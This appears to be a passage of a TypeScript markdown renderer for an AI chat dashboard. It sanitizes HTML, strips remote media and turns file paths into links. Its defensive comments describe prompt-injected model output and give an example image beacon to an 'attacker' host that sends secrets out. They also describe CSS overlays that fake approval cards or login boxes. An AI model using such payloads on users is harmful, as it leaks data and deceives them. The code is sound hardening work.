// marked 单一渲染入口（全前端共用）：所有 markdown-body 输出同源，
// 表格统一包一层 .md-table-wrap——宽表横向滚动而非把单元格压成每字一行
// （真实表格盒 width:max-content 拿 intrinsic 宽度；匿名盒方案无效，
// 详见 components.css .md-table-wrap 注释）。
import DOMPurify from 'dompurify'
import { marked } from 'marked'

export interface MarkdownRenderOptions {
  /** 换行语义：聊天=true（单换行成 <br>），文档页=false（标准 GFM）。 */
  breaks?: boolean
}

/**
 * HTML 转义（&<>"' 全量）：v-html 渲染面在异常降级路径上的兜底原语。
 * renderMarkdownHtml 是唯一消毒闸，但它依赖 marked/DOMPurify 正常工作——
 * 调用方 catch 回落时**不得**把原文直接喂 v-html（等于绕过消毒闸），
 * 必须先过本函数把活动内容降级为纯文本再进 HTML 上下文。
 */
export function escapeHtml(s: string): string {
  if (!s) return ''
  return s
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;')
    .replace(/"/g, '&quot;')
    .replace(/'/g, '&#39;')
}

/**
 * HTML 片段消毒（渲染闸与皮肤引擎 data-nb-html 共用的单一配置真相源）。
 * DOMPurify 默认净化活动内容（script / on* 事件属性 / javascript: URI）；
 * style 属性整体禁掉，`<style>` 标签同样显式禁掉——DOMPurify 默认白名单
 * **放行** `<style>` 元素（BUG-20261113-154：FORBID_ATTR 只禁属性禁不了
 * 标签），模型输出混入的样式块会原样进 DOM，构成页面级 CSS defacement
 * （position:fixed 全屏覆盖层可伪装审批卡/登录框）与 CSS 选择器外传向量。
 * 模型/皮肤内容不需要内联样式与样式块，属性+标签双禁即消灭整类 CSS
 * 注入向量。对已消毒 HTML 幂等。
 */
export function sanitizeHtmlFragment(html: string): string {
  return DOMPurify.sanitize(html, {
    FORBID_ATTR: ['style'],
    FORBID_TAGS: ['style'],
  })
}

// ---------------------------------------------------------------------------
// 远程媒体剥离（BUG-20261115-033）：DOMPurify 默认白名单**放行** img/video/
// audio 的远程 http(s) 与同源相对 src——模型输出（或被注入后的输出）混入
// `<img src="http://attacker/?d=secret">` 在 Dashboard 渲染即静默外呼（信标/
// 外传向量，无需任何工具审批；与 BUG-20261113-154 的 CSS 向量同款信任模型）。
// 同源相对路径虽不出网，但可探达 gateway GET 端点（如 /api/internal 急停）。
// 仅放行 data:image/*（内联图零网络请求；皮肤引擎 ALLOWED_DATA_URLS 同款
// 契约）。共享消毒配置 sanitizeHtmlFragment 不动（皮肤引擎 data-nb-html
// 同源消费，全局禁 img 会断皮肤内联图标）——本剥离只收窄 markdown 渲染
// 管线：聊天图片走 upload→media 附件路径不经 markdown，gateway 无 workspace
// 图片静态路由，远程/相对媒体在 markdown 里无既有消费场景。
// ---------------------------------------------------------------------------

/// 媒体元素：img 主源 + video/audio 容器 + source/track 子源（picture 内
/// source 的 srcset 同样触发网络请求，被同一选择器覆盖）。
const MEDIA_SELECTOR = 'img,video,audio,source,track'

/// 安全媒体 URL：仅内联 data:image/*（SVG 在 img 上下文按规范脚本惰性；
/// 是否存活以 DOMPurify 自身 data-URI 策略为准——本剥离只做增量收紧）。
const SAFE_MEDIA_URL_RE = /^data:image\//

function mediaUrlSafe(url: string): boolean {
  return SAFE_MEDIA_URL_RE.test(url.trim())
}

/// srcset 逐候选解析（WHATWG「parse a srcset attribute」语义）：URL 是非
/// 空白连续段——段内逗号**保留**（`data:...;base64,PAYLOAD` 的载荷逗号不是
/// 候选分隔符，朴素 split(',') 会把载荷拦腰截断），仅段尾逗号属分隔符
/// （`url1,url2` 简写形态）剥掉；URL 后跟可选描述符段（非空白非逗号，
/// 1x/2x/100w）。合法候选原样重建，全不安全返回 null（调用方摘除属性）。
function filterSrcset(value: string): string | null {
  const kept: string[] = []
  let i = 0
  const n = value.length
  while (i < n) {
    // 分隔带：空白与逗号。
    while (i < n && (value[i] === ',' || /\s/.test(value[i]))) i++
    if (i >= n) break
    // URL：非空白连续段，段内逗号保留，段尾逗号剥离。
    const start = i
    while (i < n && !/\s/.test(value[i])) i++
    let url = value.slice(start, i)
    if (url.endsWith(',')) url = url.replace(/,+$/, '')
    // 描述符：非空白非逗号连续段（可空——纯逗号分隔形态无描述符）。
    const dStart = i
    while (i < n && !/[\s,]/.test(value[i])) i++
    const desc = value.slice(dStart, i)
    if (mediaUrlSafe(url)) kept.push(desc ? `${url} ${desc}` : url)
  }
  return kept.length > 0 ? kept.join(', ') : null
}

/**
 * 从消毒后 HTML 剥离会发起网络请求的媒体加载（sanitize 之后、v-html 之前）。
 * 规则：src 不安全 → 移除元素；src 安全/缺省时逐候选过滤 srcset，poster
 * 不安全仅摘属性；img/source/track 无可用源即死元素移除；video/audio 子源
 * 全部失效时连容器一并移除。逆文档序处理（子先于父）保证容器移除判定看到
 * 子源处理后的最终形态。对无媒体 HTML 幂等直通。
 */
function stripRemoteMedia(html: string): string {
  if (!/<(?:img|video|audio|source|track)[\s>]/i.test(html)) return html
  const holder = document.createElement('div')
  holder.innerHTML = html // 已过 DOMPurify，安全
  const els = Array.from(holder.querySelectorAll(MEDIA_SELECTOR)).reverse()
  for (const el of els) {
    let hasSource = false
    const src = el.getAttribute('src')
    if (src !== null) {
      if (!mediaUrlSafe(src)) {
        el.remove()
        continue
      }
      hasSource = true
    }
    const srcset = el.getAttribute('srcset')
    if (srcset !== null) {
      const kept = filterSrcset(srcset)
      if (kept === null) el.removeAttribute('srcset')
      else {
        el.setAttribute('srcset', kept)
        hasSource = true
      }
    }
    const poster = el.getAttribute('poster')
    if (poster !== null && !mediaUrlSafe(poster)) el.removeAttribute('poster')
    if (el.tagName === 'VIDEO' || el.tagName === 'AUDIO') {
      // 子源已在逆序前轮处理完：幸存的 source 即合法源。
      if (!hasSource && !el.querySelector('source')) el.remove()
    } else if (!hasSource) {
      // img/source/track：无可用主源即死元素，移除。
      el.remove()
    }
  }
  return holder.innerHTML
}

export function renderMarkdownHtml(text: string, opts?: MarkdownRenderOptions): string {
  // 代码高亮走事后 DOM 路径（渲染后对 pre code 跑 hljs.highlightElement，
  // 见 ChatPanel renderCodeBlocks）——marked v15 已移除 highlight 选项，
  // 此处不收该参数。
  const raw = (marked as any).parse(text, {
    gfm: true,
    breaks: opts?.breaks ?? false,
  }) as string
  // marked 默认放行 raw HTML——模型输出（或被注入后的输出）混入
  // <script>/<img onerror> 会被当真渲染。此处是全部 v-html 渲染面的
  // 唯一消毒闸（2026-09-26 复检挂账高优 Canvas-#2）；hljs 高亮是消毒后
  // 的 DOM 事后增强，不受影响。消毒配置单一真相源见 sanitizeHtmlFragment
  // （皮肤引擎 data-nb-html 同源消费）；stripRemoteMedia 是消毒后的第二道
  // 增量收窄（远程/相对媒体加载剥离，仅 markdown 管线，BUG-20261115-033）。
  const html = stripRemoteMedia(sanitizeHtmlFragment(raw))
  // 锚规范化先行：死锚清理解包、带 scheme 的 href 统一外部地址待遇（不再
  // 误收编）、scheme-less 路径 href 收编 file-link、其余 scheme-less 解包为
  // 文本——解包出的路径文本随后被 linkifyFilePaths 正常收编。
  const normalized = normalizeAnchors(html)
  // marked 输出的表格标签无属性、形态稳定——就地包装为滚动容器。
  const linked = linkifyFilePaths(normalized)
  return linked
    .replace(/<table>/g, '<div class="md-table-wrap"><table>')
    .replace(/<\/table>/g, '</table></div>')
}

// ---------------------------------------------------------------------------
// 文件路径 linkify（2026-10-19 用户报告问题 2：模型输出 markdown 里的文件
// 路径在 UI 上不可点击，用户得手动翻目录找文件）。
//
// 安全面：入口是**消毒后**的 DOM——本函数只把文本节点中的 token 包成
// `<a class="file-link" data-path>` 或外链 `<a href>`（textContent/setAttribute
// 赋值，无 innerHTML 注入面），跳过已有 <a> 与代码块 <pre>。点击行为由
// ChatPanel 事件委托调 WSAPI `fs.open`，后端做 containment + 扩展名白名单
// （防「模型写 evil.bat → 聊天链接 → 点击执行」链——非白名单类型降级为文件
// 管理器定位，不执行）。
//
// URL 与路径的分界纪律（2026-12-28 URL 撕裂教训固化）：
// 1. URL 结构段整段认领（唯一承重防线）——URLISH_SPAN_RE 认两类起头：
//    scheme + 冒号 + 分隔符（http:// 、http:/ 、file:/C:/… 、https:\…）与
//    host:port + 分隔符（localhost:8080/ 、127.0.0.1:8000/ ）。命中段从
//    起头一路占到空白/引号/尖括号，整段先占位；其中 http(s)/ftp + 双分隔符
//    （`/` `\` 任意组合；marked autolink 同款 scheme 集）→ 外链，其余整段
//    不碰不包
//    （禁区）。路径臂只扫段外的 gap——URL 里的文件名、扩展名、端口数字
//    永不被二次处理成 file-link（http://evil.com/file.md 的 file.md 不成
//    file-link）。原始腐蚀形态正是路径臂在 http:// 的 `p:` 处起劈：盘符臂
//    = 单字母+冒号+分隔符，恰好是 URL 中段的子串，网页被撕成 p://…
//    file-link（点击走 fs.open 打不开）。盘符臂自身救不了——给它加词首
//    负向后行只是把撕裂挪成「URL 头 + 尾巴 file-link」，分界只能靠 URL
//    结构段先占位。
// 2. 「冒号前不止一个 scheme/主机名字符」= URL 结构强信号。单字母 + 冒号 +
//    分隔符是盘符路径（C:\ 、C:/、含 C:// 双斜杠手滑形态），与词首单字母
//    自定义 scheme（p://）同形——歧义形态保持旧行为按盘符路径认；URL 中段
//    的单字母永远跟在多字符 scheme 后面，被第 1 条整段认领，轮不到盘符臂。
// 3. 路径 token 必须从头起——相对路径命中若只是某个绝对形态词
//    （/home/… 、//server/… 、~/…）的尾巴，成链只会得到一条丢头的假相对
//    路径，不成链（isAbsoluteHeadTail）。
// 新增匹配臂必须表态：落在哪个区间通道（URL 结构段 / gap 内路径）、与既有
// 臂的互斥关系——**不许往 PATH_TOKEN_RE 加裸子串臂**。区间计算集中在纯
// 函数 computeLinkSpans（text → spans，不碰 DOM）；DOM 消费层只负责按
// spans 切片替换。
// ---------------------------------------------------------------------------

/// 白名单扩展名（与后端 fs.rs OPENABLE_EXTENSIONS 口径一致；裸文件名与
/// 带目录的相对路径必须命中白名单才成链，压普通英文句子的误链面）。
const LINKABLE_EXTS = 'md|txt|log|json|csv|pdf|png|jpg|jpeg|gif|webp|bmp'

/// 相对路径段字符：ASCII 词字符 + CJK 统一表意（含扩展 A）+ `@` `.` `-`
/// （连字符置尾免成区间）。中文文件名/目录名（`docs/总结.md`）是本环境
/// 常态——JS `\w` 只认 ASCII，不补 CJK 则中文相对路径永远不成链。
const SEG = `[\\w\\u3400-\\u4dbf\\u4e00-\\u9fff@.-]`

/// 路径 token 三形态合一（子串 matchAll 扫描——URL 结构段已先行整段占位，
/// 本正则只在段外 gap 内跑，互斥由 computeLinkSpans 保证）：
/// 1. Windows 绝对路径（盘符 + 根 + 非空白段——无扩展名也收，点击开目录；
///    `[^\s...]` 天然收 CJK）。
/// 2. 带目录的相对路径（`src/notes.md`、`./reports/x.log`、`docs/总结.md`）；
/// 3. 裸文件名（`README.md`——必须命中白名单扩展名；**保持 ASCII 段类**：
///    收 CJK 会把「这是README.md」的「这是」吞进路径，反而退化）。
///   （`*` 不进字符类，markdown 强调 `**x**` 不会被吞。）
const PATH_TOKEN_RE = new RegExp(
  `[A-Za-z]:[\\\\/][^\\s<>\\\`"']*` +
    `|(?:${SEG}+[\\\\/])+${SEG}+` +
    `|[\\w@.-]+\\.(?:${LINKABLE_EXTS})\\b`,
  'g',
)
/// BUG-20261229-012：路径预筛改**线性必要条件超集**——PATH_TOKEN_RE 自身的
/// arm2/arm3 是嵌套量词回溯形态，在超长无分隔 run 上整体 O(run²)，不能拿
/// 整段正则做预筛。线性超集：arm2 命中必有 SEG+分隔符+SEG 邻接三字符窗；
/// arm3 命中必有 `.扩展名`（白名单扩展名全字母起头）；arm1（盘符）必有
/// `:` 后随分隔符，由 URLISH_CANDIDATE_TEST_RE 覆盖。超集放行的假阳性交给
/// computeLinkSpans 自然落空，不会漏。
const PATH_LINEAR_TEST_RE = new RegExp(`${SEG}[\\\\/]${SEG}|\\.[A-Za-z]`)

/// host:port 起头（`localhost:8080/`、`127.0.0.1:8000/`、`[::1]:8080/`）：
/// 无 scheme 的开发地址同样不是本地路径（端口 2–5 位，后随分隔符）。
const HOST_PORT_PREFIX =
  `(?:[A-Za-z0-9-]+(?:\\.[A-Za-z0-9-]+)*|\\[[0-9A-Fa-f:.]+\\]):\\d{2,5}(?=[\\\\/])`

/// URL 结构段起头 + 整段（URL 通道与禁区的单一提取器，分界纪律第 1 条）。
/// 「冒号前不止一个 scheme 字符」是 URL 结构的强信号，捕获组 1 = scheme +
/// 冒号（后随分隔符——含少一个斜杠的 `http:/` 、`file:/C:/…` 与反斜杠形态）；
/// 无捕获组 = host:port 形态。单字母 + 冒号 + 分隔符（`C:\`、`C://`）是
/// 盘符路径不在此列（纪律第 2 条）。命中段从起头一路占到空白/引号（含
/// 反引号）/尖括号为止（整段占位；反斜杠算段内字符——`https:\\x`、`\/`
/// 转义残留这类畸形 URL 形态也要整段认领，不能让路径臂钻进去）；段内含
/// `(` `)`（维基 URL）——裁尾交给 trimUrlToken 的括号平衡回补。
const URLISH_SPAN_RE = new RegExp(
  `(?:([A-Za-z][A-Za-z0-9+.-]+:)[\\\\/]|${HOST_PORT_PREFIX})[^\\s<>\\\`"']*`,
  'g',
)
/// 无 g 副本——只做**线性预筛**，不用整段正则做预筛：整段正则的 scheme 臂
/// （`[A-Za-z0-9+.-]+:`）在超长无分隔字母数字串上每个起点都要回溯到串尾，
/// 整体 O(n²)；这里锚在冒号上（每个冒号 O(1)）——URL 结构段的冒号必随分隔符
/// （scheme 形态）或 2–5 位端口 + 分隔符（host:port 形态），是必要条件的超集：
/// 预筛放行的假阳性交给整段扫描自然落空，不会漏。预筛自身线性，但放行内容
/// 的**整段扫描仍是回溯型**——超长 run 的扫描成本由下方 run 长度闸统一封顶
/// （BUG-20261229-012）。
const URLISH_CANDIDATE_TEST_RE = /:(?=[\\/])|:(?=\d{2,5}(?=[\\/]))/
/// token 起头的 URL 结构形态（isLinkablePath 的纵深防线，同源定义）。
const URLISH_HEAD_TEST_RE = new RegExp(
  `^(?:(?:[A-Za-z][A-Za-z0-9+.-]+:)[\\\\/]|${HOST_PORT_PREFIX})`,
)

/// BUG-20261229-012：单 run 长度硬上限。回溯型扫描（PATH_TOKEN_RE 的
/// SEG+ 臂、URLISH_SPAN_RE 的 scheme 臂）在超长无分隔 run 上每个起点都要
/// 回溯到串尾 → O(run²)，实测 40000 字符 run ≈ 2.6s 主线程冻结（退化 LLM
/// 重复输出 / 恶意粘贴 / 分享页均可触达）。run 字符集 = 各回溯臂量词字符类
/// 的并集（\w + CJK 表意两段 + @ . - +）——闸不 trip ⇒ 每个回溯 run ≤ 上限
/// ⇒ 扫描整体 O(n×512) 线性有界；闸 trip ⇒ 该文本节点整段诚实跳过（不成
/// 链，文本原样保留）。512 = 2× NTFS 单段 255 上限，真实路径永不误伤。
const MAX_TOKEN_RUN = 512

/// 线性 run 扫描（charCodeAt 单趟 O(n)）：连续落入回溯字符类的 run 超上限
/// 即真。computeLinkSpans 入口与 linkifyFilePaths 逐节点预检共用。
function hasOverlongRun(text: string): boolean {
  let run = 0
  for (let i = 0; i < text.length; i++) {
    const c = text.charCodeAt(i)
    const inClass =
      (c >= 48 && c <= 57) || // 0-9
      (c >= 65 && c <= 90) || // A-Z
      (c >= 97 && c <= 122) || // a-z
      c === 95 || // _
      c === 46 || // .
      c === 45 || // -
      c === 43 || // +
      c === 64 || // @
      (c >= 0x3400 && c <= 0x4dbf) || // CJK 扩展 A
      (c >= 0x4e00 && c <= 0x9fff) // CJK 统一表意
    if (inClass) {
      run++
      if (run > MAX_TOKEN_RUN) return true
    } else {
      run = 0
    }
  }
  return false
}

/// 尾部标点裁剪：贪婪匹配会把句尾 `。` `）` `)` 等吞进 token，成链前剥掉。
const TRAILING_PUNCT_RE = /[.,;:!?)\]}>'"`、。，；：！？）】》」』]+$/

function trimToken(raw: string): string {
  const trimmed = raw.replace(TRAILING_PUNCT_RE, '')
  // Windows 绝对路径至少要有一段内容（`C:\` 纯盘根不成链）。
  if (/^[A-Za-z]:[\\/]/.test(trimmed) && trimmed.length <= 3) return ''
  return trimmed
}

/** 判定 token 是否值得成链：绝对路径直接过；相对/裸名必须白名单扩展名。 */
function isLinkablePath(tok: string): boolean {
  if (!tok) return false
  // URL 结构形态不是本地路径——区间互斥（computeLinkSpans）已保证路径臂
  // 不进 URL 结构段，这里是纵深防线：互斥失灵时不把
  // http://evil.com/file.md 的尾巴收编成 file-link。
  if (URLISH_HEAD_TEST_RE.test(tok)) return false
  if (/^[A-Za-z]:[\\/]/.test(tok)) return true
  const m = tok.match(new RegExp(`\\.(?:${LINKABLE_EXTS})$`, 'i'))
  return m !== null
}

/// URL token 裁尾后的括号平衡回补：TRAILING_PUNCT 的括号族闭合字符会把
/// 维基形态 `http://x/A_(b)`、引用形态 `http://x/a[1]`、模板形态 `…{{v}}`
/// 与 CJK 形态 `…/算法（计算机术语）` 的闭合括号裁掉（URL 破损）——被裁段
/// 以括号族闭合字符起头且 token 内对应开括号更多时逐个还原，平衡即停
/// （正文不平衡括号 `http://x/a)` 仍被裁）。BUG-20261228-099：回补原先只认
/// `)`；BUG-20261228-102：`]` 之外 `}` 与全角 `）】》」』` 同族漏网一并收编
/// （闭/开对照表 BRACKET_CLOSE_TO_OPEN）。
const BRACKET_CLOSE_TO_OPEN: Record<string, string> = {
  ')': '(',
  ']': '[',
  '}': '{',
  '）': '（',
  '】': '【',
  '》': '《',
  '」': '「',
  '』': '『',
}

function trimUrlToken(raw: string): string {
  let t = raw.replace(TRAILING_PUNCT_RE, '')
  // BUG-20261229-012：括号计数一次成形、追加时增量维护——原逐轮回扫全量
  // countChar 是 O(t²) 形态（超长括号串 URL token 可拖秒级），语义不变。
  const counts = new Map<string, number>()
  for (const c of t) counts.set(c, (counts.get(c) ?? 0) + 1)
  while (t.length < raw.length) {
    const close = raw[t.length]
    const open = BRACKET_CLOSE_TO_OPEN[close]
    if (open === undefined) break
    if ((counts.get(open) ?? 0) <= (counts.get(close) ?? 0)) break
    t += close
    counts.set(close, (counts.get(close) ?? 0) + 1)
  }
  return t
}

/** 单个 linkify 区间：start/end 是 token 本体，tailLen 是被裁掉的尾部标点长度。 */
interface LinkSpan {
  start: number
  end: number
  tailLen: number
  kind: 'url' | 'path'
  token: string
}

/**
 * 丢头尾巴判定（分界纪律第 3 条）：相对路径命中紧跟在分隔符之后，且所在
 * 词以分隔符或 `~/` 起头（`/home/…`、`//server/…`、`\server\…`、`~/…`）——
 * 词头是路径臂表示不了的绝对形态（POSIX 根 / UNC / home），命中只是它的
 * 尾巴，成链=丢头的假相对路径（相对工作区根解析必落空）。省略号/变量前缀
 * （`…/docs/a.md`、`${WS}/docs/a.md`）不在列：尾巴本身是合法相对路径，
 * 照常成链。只在单 gap 内回溯（gap 以空白或引号/尖括号起头）。
 */
function isAbsoluteHeadTail(seg: string, localAt: number): boolean {
  if (localAt === 0) return false
  const prev = seg[localAt - 1]
  if (prev !== '/' && prev !== '\\') return false
  // BUG-20261229-012：回走距离硬上限——标点/全角字符打断 run 但不打断词，
  // run 闸管不到超长词头；逐 token 无界回走是二次方形态。超限看不到词头 =
  // 无法证实「非绝对词头」，保守按丢头尾巴处理（不成链，文本原样保留）。
  let s = localAt - 1
  let steps = 0
  while (s > 0 && !/\s/.test(seg[s - 1])) {
    s--
    if (++steps > MAX_TOKEN_RUN) return true
  }
  return /^(?:[\\/]|~[\\/])/.test(seg.slice(s, localAt))
}

/**
 * 单文本节点内的链接区间计算（纯函数，不碰 DOM）：两类区间互斥显式。
 * 1. URL 结构段整体扫描（URLISH_SPAN_RE，整段占位）——http(s)/ftp + 双分隔符
 *    （`/` `\` 任意组合；marked autolink 同款 scheme 集）→ URL
 *    span（外链）；其余（其他 scheme、单分隔符 scheme 形态、host:port）
 *    → 禁区（不生成链）；被裁掉的尾部标点还原为普通文本；
 * 2. 剩余 gap 内路径 token → path span（丢头尾巴不成链）。
 */
function computeLinkSpans(text: string): LinkSpan[] {
  // BUG-20261229-012：超长 run 文本整段诚实跳过——两类回溯型扫描（URL 结构
  // 段整段 + gap 内路径臂）在此封顶为线性有界；spans 为空 ⇒ replaceTokensIn
  // 原样保留文本节点。
  if (hasOverlongRun(text)) return []
  const spans: LinkSpan[] = []
  const taken: Array<[number, number]> = []
  for (const m of text.matchAll(URLISH_SPAN_RE)) {
    const at = m.index ?? 0
    const raw = m[0]
    // 整段占位（URL 或禁区都保护——路径臂永不进 URL 结构段）。
    taken.push([at, at + raw.length])
    const scheme = m[1]
    if (!scheme) continue // host:port 形态：禁区
    // 外链只认 marked autolink 同款 scheme 集（http/https/ftp）+ scheme 后双分隔符
    // （`/` `\` 任意组合：特殊 scheme 下浏览器把 `\` 当 `/` 解析，`https:\/x`
    // （JSON 转义残留）与 `https:\\x` 点击同样可达）——本通道的职责是兜 autolink
    // 没接手的形态，语法口径与之对齐；单分隔符形态（http:/x）与其他 scheme 一律
    // 禁区（marked 不自动链接，不自作主张）。
    if (!/^(?:https?|ftp):[\\/]{2}/i.test(raw)) continue
    const tok = trimUrlToken(raw)
    // 主体 host-start 判定：scheme 后的分隔符 run（≥2 个 `/` `\` 任意混合）整段
    // 跳过，run 后必须紧跟 host 起头字符（字母/数字/`-`/`[`——marked autolink
    // 的 host 起步集同款）。WHATWG 解析器对多余分隔符宽容（`https:////x` 归一
    // `https://x/`、JSON 转义残留 `https:\/\/x.md` 四字符两对分隔符同样可达），
    // 故 run 多长都可；run 后没有 host 字符才是真残缺：`http://`（截断，浏览器
    // 抛 Invalid URL）、`http://，`（CJK 标点邻接，host 起步集外，marked 同款
    // 不接手）不链。
    if (!/^[\\/]{2,}[a-z0-9[\]-]/i.test(tok.slice(scheme.length))) continue
    spans.push({
      start: at,
      end: at + tok.length,
      tailLen: raw.length - tok.length,
      kind: 'url',
      token: tok,
    })
  }
  // 已占区间求 gap，路径臂只扫 gap（区间互斥的实现本体）。
  taken.sort((a, b) => a[0] - b[0])
  let cursor = 0
  const gaps: Array<[number, number]> = []
  for (const [s, e] of taken) {
    if (s > cursor) gaps.push([cursor, s])
    cursor = Math.max(cursor, e)
  }
  if (cursor < text.length) gaps.push([cursor, text.length])
  for (const [gs, ge] of gaps) {
    const seg = text.slice(gs, ge)
    for (const m of seg.matchAll(PATH_TOKEN_RE)) {
      const tok = trimToken(m[0])
      if (!isLinkablePath(tok)) continue
      const localAt = m.index ?? 0
      // 丢头尾巴判定只对相对形态生效（盘符绝对路径自带根）。
      if (!/^[A-Za-z]:[\\/]/.test(m[0]) && isAbsoluteHeadTail(seg, localAt)) continue
      spans.push({
        start: gs + localAt,
        end: gs + localAt + tok.length,
        tailLen: m[0].length - tok.length,
        kind: 'path',
        token: tok,
      })
    }
  }
  spans.sort((a, b) => a.start - b.start)
  return spans
}

function makeExtLink(url: string): HTMLAnchorElement {
  const a = document.createElement('a')
  a.setAttribute('href', url)
  a.setAttribute('target', '_blank')
  a.setAttribute('rel', 'noopener noreferrer')
  a.textContent = url
  return a
}

function makeFileLink(path: string): HTMLAnchorElement {
  const a = document.createElement('a')
  a.className = 'file-link'
  a.dataset.path = path
  a.textContent = path
  a.title = '打开文件'
  return a
}

/** 单个文本节点内的链接区间 → 锚序列替换（按 computeLinkSpans 切片）。 */
function replaceTokensIn(node: Text): void {
  const text = node.data
  const spans = computeLinkSpans(text)
  if (spans.length === 0) return
  const frag = document.createDocumentFragment()
  let idx = 0
  for (const s of spans) {
    if (s.start > idx) frag.append(document.createTextNode(text.slice(idx, s.start)))
    if (s.kind === 'url') frag.append(makeExtLink(s.token))
    else frag.append(makeFileLink(s.token))
    // 被裁掉的尾部标点还原为普通文本。
    if (s.tailLen > 0) {
      frag.append(document.createTextNode(text.slice(s.end, s.end + s.tailLen)))
    }
    idx = s.end + s.tailLen
  }
  if (idx < text.length) frag.append(document.createTextNode(text.slice(idx)))
  node.replaceWith(frag)
}

/**
 * 消毒后 HTML 的链接 linkify（sanitize 之后、v-html 之前调用）：路径 →
 * file-link、裸文本 http(s)/ftp URL → 外链（marked autolink 先接手大部分裸
 * URL——本通道只兜 autolink 没接手的形态，如行内代码内、被前导字符粘住的
 * URL）；URL 结构段（其他 scheme、host:port 等）整段禁区不成链。只处理文本
 * 节点；已有 <a> 内与代码块 <pre> 内跳过（inline <code> 参与——模型常用行内
 * 代码包路径，URL 与路径同待遇可点击）。
 */
export function linkifyFilePaths(html: string): string {
  if (!PATH_LINEAR_TEST_RE.test(html) && !URLISH_CANDIDATE_TEST_RE.test(html)) return html
  const holder = document.createElement('div')
  holder.innerHTML = html // 已过 DOMPurify，安全
  const walker = document.createTreeWalker(holder, NodeFilter.SHOW_TEXT)
  const targets: Text[] = []
  while (walker.nextNode()) {
    const t = walker.currentNode as Text
    const parent = t.parentElement
    if (!parent || parent.closest('a, pre')) continue
    // 外来内容（SVG 等）文本不 linkify：本函数产出的 <a> 是 HTML 命名空间
    // 元素，塞进 SVG 子树不渲染（SVG 只认自身命名空间的 <a>）——路径 token
    // 视觉上凭空消失。SVG 图（模型常画流程图/架构图）内的路径字样保留原
    // 文本最诚实；SVG 内链接收编归 normalizeAnchors 的命名空间安全臂。
    if (parent.namespaceURI && parent.namespaceURI !== 'http://www.w3.org/1999/xhtml') continue
    // BUG-20261229-012：超长 run 节点整段诚实跳过（run 闸先于一切回溯型
    // 预筛/扫描；computeLinkSpans 入口同闸兜底双保险）。
    if (hasOverlongRun(t.data)) continue
    if (PATH_LINEAR_TEST_RE.test(t.data) || URLISH_CANDIDATE_TEST_RE.test(t.data)) targets.push(t)
  }
  for (const t of targets) replaceTokensIn(t)
  return holder.innerHTML
}

// ---------------------------------------------------------------------------
// 锚规范化：markdown 链接与 file-link 两条形态同一真相源。marked 把
// [label](dest) 一律渲染成 <a href>，而 linkifyFilePaths 显式跳过已有 <a>——
// 同一本地路径「纯文本写」成 file-link（点击走 fs.open 安全打开），「链接
// 语法写」却是裸 href，无任何委托拦截 → 浏览器按相对 URL 导航（报错页）。
// 本 pass 在消毒后 DOM 上先清死锚再分五类：
// 1. 死锚（无 href）——DOMPurify 摘 href 后残留的裸 <a>（[x](p://y) 形态）
//    有链接样式但点不动，假可点击观感；解包为纯文本（label 保留，路径/URL
//    字样若在 label 里随后被 linkifyFilePaths 正常处理）。
// 2. 页内锚点（# 开头）不动；
// 3. mailto/tel 不动（浏览器原生处理）；
// 4. 任意其他带 scheme 的 href（http(s)/ftp/ws/自定义）= 外部地址，统一
//    补 target=_blank + rel noopener（不把 Dashboard 整页导航走）。http(s)
//    与其他 scheme 同待遇是刻意的：scheme 前缀是 URL 语义强信号，非
//    http(s) 的带 scheme href（ftp://evil.com/file.md）绝不落 scheme-less
//    桶被误收编成 file-link——2026-12-28 撕裂教训的第二腐蚀源；
// 5. scheme-less：路径形态（与纯文本 arm 同一 isLinkablePath/白名单口径）
//    收编 file-link——含 origin 绝对 / 协议相对 / home 词头的 href（`/api/…`、
//    `//host/…`、`~/…`，非字母起头能穿过 DOMPurify）：href 在场 = 页面导航
//    面（SPA 路由/跨站跳转），收编即消灭（href 摘除 + data-path 承载，
//    fs.open 对工作区外路径诚实报错兜底）；其余非路径形态（裸词）解包为
//    纯文本——`.markdown-body a` 有链接样式，保元素删 href 会留假可点击
//    观感，解包才诚实。
// （DOMPurify 已把 javascript:/data: 等活动 scheme 连 href 摘掉；盘符形态
// href（`C:\...`/`C:/...`）现状同样在 DOMPurify 层被整体摘除——防御臂见
// normalizeAnchors 内注释；到不了本 pass 时 label 保留、无导航，属上游已
// 中性化。）
// 注意 marked 对 href 跑 encodeURI
// （中文/空格/反斜杠 → 百分号编码），判定与 data-path 都基于解码后的原始
// 路径；解不开（坏编码）按不可信处理解包。
// ---------------------------------------------------------------------------

/// 行号后缀（`path.md:12`）：fs.open 不认识 `:行号`，收编前剥掉；只认
/// 「冒号紧邻数字且在结尾」（`C:\dir` 盘符冒号不在结尾，不受影响）。
const HREF_LINE_SUFFIX_RE = /:\d+$/

/// 带 scheme 的 href（RFC 3986 scheme 形态：字母起头 + [A-Za-z0-9+.-]* +
/// 冒号）。mailto/tel 之外的命中 = 外部地址。盘符形态（`C:\`）形似 scheme
/// 但不是——normalizeAnchors 的调用方须先排除（见内注释）。
const HREF_SCHEME_RE = /^[A-Za-z][A-Za-z0-9+.-]*:/i

/// 盘符形态 href（`C:\`/`C:/`）——不是 URL scheme。
const HREF_DRIVE_RE = /^[A-Za-z]:[\\/]/

function unwrapAnchor(a: HTMLAnchorElement): void {
  a.replaceWith(...Array.from(a.childNodes))
}

function normalizeAnchors(html: string): string {
  if (!/<a[\s>]/i.test(html)) return html
  const holder = document.createElement('div')
  holder.innerHTML = html // 已过 DOMPurify，安全
  // 死锚清理（先行）：file-link 在本 pass 之后由 linkifyFilePaths 生成
  // （无 href、有 data-path），不受本循环影响。
  for (const a of Array.from(holder.querySelectorAll('a'))) {
    if (a.namespaceURI && a.namespaceURI !== 'http://www.w3.org/1999/xhtml') continue
    if (a.hasAttribute('href') || a.hasAttribute('name') || a.hasAttribute('id')) continue
    unwrapAnchor(a)
  }
  for (const a of Array.from(holder.querySelectorAll<HTMLAnchorElement>('a[href]'))) {
    const href = a.getAttribute('href') ?? ''
    if (href.startsWith('#')) continue // 页内锚点
    if (!HREF_DRIVE_RE.test(href) && HREF_SCHEME_RE.test(href)) {
      if (/^(mailto|tel):/i.test(href)) continue
      // 外部地址（含 http(s) 与其他任意 scheme）：新窗口打开，不把
      // Dashboard 整页导航走；rel 防反向接管。
      a.setAttribute('target', '_blank')
      a.setAttribute('rel', 'noopener noreferrer')
      continue
    }
    // 盘符形态 href（C:\、C:/）落到 scheme-less 流程：与纯文本 arm 同一
    // isLinkablePath 口径收编（fs.open 后端 containment 兜底），不当外链
